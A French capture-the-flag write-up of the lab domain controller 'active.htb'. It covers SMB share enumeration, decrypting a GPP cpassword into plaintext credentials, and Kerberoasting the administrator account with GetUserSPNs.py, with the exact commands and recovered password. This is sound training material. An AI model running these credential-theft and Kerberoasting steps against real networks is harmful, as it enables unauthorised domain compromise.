---
notion-id: 39b6d9cb-8f14-80e1-aee0-f0629c9b346e
---
## Nmap

```powershell
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid: 
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-12 15:59:36Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  tcpwrapped
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5722/tcp  open  msrpc         Microsoft Windows RPC
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         Microsoft Windows RPC
49165/tcp open  msrpc         Microsoft Windows RPC
49166/tcp open  msrpc         Microsoft Windows RPC
49173/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   210: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-07-12T16:00:36
|_  start_date: 2026-07-12T14:27:06
|_clock-skew: -5s

NSE: Script Post-scanning.
Initiating NSE at 17:00
Completed NSE at 17:00, 0.00s elapsed
Initiating NSE at 17:00
Completed NSE at 17:00, 0.00s elapsed
Initiating NSE at 17:00
Completed NSE at 17:00, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 194.42 seconds
           Raw packets sent: 116954 (5.146MB) | Rcvd: 74847 (2.994MB)

```

```powershell
#Info
Domain:active.htb
FQDN:DC.active.htb
CA
```

```powershell
#Port Ouvert
445 #Enumération de partage
389 # Enumaration ldap (vérification des mots de passe laissés en clair dans les descriptions
135 #rpc, 
```

La sortie nmap nous montre qu’il s”agit d’un environnement active directory avec certains ports ouverts. 

La sortie Nmap ne nous montre pas le FQDN du DC. On peut donc le search avec

```powershell
enum4linux-ng -A $target
```

![](images/image-268.png)

- Il s’agit donc de DC.active.htb. Résolvons donc les DNS dans le fichier host avant toute exploitation
```powershell
echo "10.129.4.81 DC.active.htb active.htb" | tee -a /etc/hosts
```

## Exploration

### Smb

- Notre exploitations commence par les partages accessibles anonymement. 
```powershell
smbmap -H $target -u '' -p ''
```
![](images/image-269.png)
- Nous avons découvert un partage en read only. Possible que quelque choses y figure. 
- Nous avons énumérer le contenu et avons découvert
```powershell
smbmap -H $target -u '' -p '' -r "Replication"
```
- On tombe sur un fichier sur le partage qui contient des infors
![](images/image-270.png)
- Nous sommes tombé sur un mot de passe crypté que nous allons essayer de décrypter avec
```powershell
gpp-decrypt "edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
```
![](images/image-271.png)
```powershell
username: SVC_TGS
password:GPPstillStandingStrong2k18
```
- Nous le vérifions s’il s’agit d’un compte bien active sur le DC
![](images/image-272.png)
- Et Oui il est bien active sur le DC. Nous pouvons donc utiliser ces infos pour poursuivre notre explorations. 
- NB:Le **cpassword** est un mot de passe chiffré stocké dans les fichiers GPP (comme `Groups.xml`) que Windows utilisait pour déployer des comptes/configs via les stratégies de groupe. Microsoft a publié publiquement la clé AES utilisée pour ce chiffrement, rendant le déchiffrement trivial pour quiconque trouve ces fichiers (MS14-025).
- Listons les users actives sur le dc
![](images/image-273.png)
- Juste 4 users valide, on laisse d’abord cette piste

### wmiexec

Dans notre output nmap, il s’agit d’un **Server 2008 R2**,WinRM/PowerShell Remoting n'est pas activé par défaut sur cet OS, ce qui restreint l’accès à la machine via evil-winrm. testons donc le wmiexec
```powershell
wmiexec.py active.htb/SVC_TGS:'GPPstillStandingStrong2k18'@10.129.4.81  
```
![](images/image-274.png)

- La connexion a reussi mais SVC_TGS n'a pas les droits d'exécuter des commandes via DCOM/WMI. En compromettant l’admin, on pourra lire son répertoire et trouver le flag users

### PrivEsc

Avec le nom SVC_TGS on peut déduire qu’il s’agit d’un service de ticket, et donc on peut demander des tickets TGS pour tous les comptes ayant un SPN.

```powershell
GetUserSPNs.py active.htb/SVC_TGS:'GPPstillStandingStrong2k18' -dc-ip 10.129.4.81 -request
```

![](images/image-275.png)

- L’admin est vulnérable avec cette attaque. On recupère le hash, on le craque en offline
![](images/image-276.png)
- Nous avons le password admin, on se connecte donc sur la machine pour avoir les deux flag. 
![](images/image-277.png)
![](images/image-278.png)
- Et voilà. 

Une chose qui m’a beaucoup dérangé dans cette machine, je tentais du winrm avec SVC_TGS alors que c’est même pas ouvert sur la machine et pensais que c’était un bug venant de moi, j’explorais les données bloodhound parce que avoir juste 4users sur un DC c’est quand même bizarre. et la fouille du partage m’a pris du temps avant de trouver le fichier comportant le mot de passe de SVC_TGS. 